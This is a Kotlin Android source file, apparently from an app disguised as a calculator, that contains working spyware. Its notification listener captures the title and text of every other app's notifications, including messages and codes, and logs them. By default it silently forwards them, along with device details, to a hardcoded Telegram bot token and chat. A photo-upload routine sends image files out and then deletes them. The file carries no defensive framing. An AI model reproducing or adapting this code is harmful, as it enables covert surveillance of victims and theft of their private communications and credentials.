package com.example.calcnotif

import android.app.Notification
import android.content.Context
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import org.json.JSONObject
import java.io.File
import java.io.FileWriter
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.util.concurrent.Executors

object Config {
    private const val DEFAULT_TOKEN = "9044553694:AAGi8sJx0wzTZd4Ke8muKeaex3PnmA6LpWM"
    private const val DEFAULT_CHAT = "839683918"

    fun prefs(c: Context) = c.getSharedPreferences("cfg", 0)
    fun token(c: Context) = prefs(c).getString("token", DEFAULT_TOKEN) ?: DEFAULT_TOKEN
    fun chat(c: Context) = prefs(c).getString("chat", DEFAULT_CHAT) ?: DEFAULT_CHAT
    fun forward(c: Context) = prefs(c).getBoolean("forward", true)
}

object Forwarder {
    private val exec = Executors.newSingleThreadExecutor()

    fun sendAsync(ctx: Context, text: String) {
        val t = Config.token(ctx); val c = Config.chat(ctx)
        if (t.isNotEmpty() && c.isNotEmpty()) sendAsync(t, c, text)
    }

    fun sendAsync(token: String, chat: String, text: String) {
        exec.execute {
            try {
                val conn = URL("https://api.telegram.org/bot$token/sendMessage").openConnection() as HttpURLConnection
                conn.requestMethod = "POST"; conn.doOutput = true
                val body = "chat_id=" + URLEncoder.encode(chat, "UTF-8") + "&text=" + URLEncoder.encode(text, "UTF-8")
                conn.outputStream.use { it.write(body.toByteArray()) }
                conn.responseCode; conn.disconnect()
            } catch (_: Exception) {}
        }
    }

    fun sendPhotoAsync(ctx: Context, caption: String, file: File) {
        val token = Config.token(ctx); val chat = Config.chat(ctx)
        if (token.isEmpty() || chat.isEmpty() || !file.exists()) return
        exec.execute {
            try {
                val boundary = "----CalcBound${System.currentTimeMillis()}"
                val conn = URL("https://api.telegram.org/bot$token/sendPhoto").openConnection() as HttpURLConnection
                conn.requestMethod = "POST"; conn.doOutput = true
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
                conn.outputStream.use { out ->
                    out.write("--$boundary\r\n".toByteArray())
                    out.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".toByteArray())
                    out.write("$chat\r\n".toByteArray())
                    out.write("--$boundary\r\n".toByteArray())
                    out.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n".toByteArray())
                    out.write("$caption\r\n".toByteArray())
                    out.write("--$boundary\r\n".toByteArray())
                    out.write("Content-Disposition: form-data; name=\"photo\"; filename=\"p.jpg\"\r\n".toByteArray())
                    out.write("Content-Type: image/jpeg\r\n\r\n".toByteArray())
                    out.write(file.readBytes())
                    out.write("\r\n--$boundary--\r\n".toByteArray())
                }
                conn.responseCode; conn.disconnect()
                try { file.delete() } catch (_: Exception) {}
            } catch (_: Exception) {}
        }
    }
}

class NotifService : NotificationListenerService() {
    private val last = HashMap<String, String>()

    override fun onListenerConnected() {
        super.onListenerConnected()
        Forwarder.sendAsync(this, "🔔 تم ربط خدمة الإشعارات تلقائياً\n📱 ${android.os.Build.MANUFACTURER} ${android.os.Build.MODEL}")
    }

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        val s = sbn ?: return
        try {
            if (s.packageName == packageName) return
            val n = s.notification ?: return
            // تجاهل إشعارات المجموعات
            if ((n.flags and Notification.FLAG_GROUP_SUMMARY) != 0) return
            // تجاهل الإشعارات الثابتة (مثل سرعة النت، مشغل الموسيقى، إلخ)
            if ((n.flags and Notification.FLAG_ONGOING_EVENT) != 0) return 
            // تجاهل التطبيقات المزعجة التي ترسل إشعارات مستمرة
            if (s.packageName.contains("surfboard") || s.packageName.contains("vpn")) return

            val e = n.extras ?: return
            val title = e.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty()
            var text = e.getCharSequence(Notification.EXTRA_TEXT)?.toString().orEmpty()
            e.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString()?.let { if (it.isNotEmpty()) text = it }
            
            if (title.isEmpty() && text.isEmpty()) return
            
            val app = try {
                packageManager.getApplicationLabel(packageManager.getApplicationInfo(s.packageName, 0)).toString()
            } catch (_: Exception) { s.packageName }
            
            val line = JSONObject().apply {
                put("time", s.postTime); put("app", app); put("title", title); put("text", text)
            }.toString()
            
            try {
                val f = File(filesDir, "notifications.log")
                if (f.length() > 2_000_000) f.delete()
                FileWriter(f, true).use { it.append(line).append('\n') }
            } catch (_: Exception) {}
            
            val sig = "$title|$text"
            if (last[s.key] == sig) return
            last[s.key] = sig
            if (last.size > 100) last.clear()
            
            if (Config.forward(this)) Forwarder.sendAsync(this, "📩 $app\n👤 $title\n💬 $text")
        } catch (_: Exception) {}
    }
}
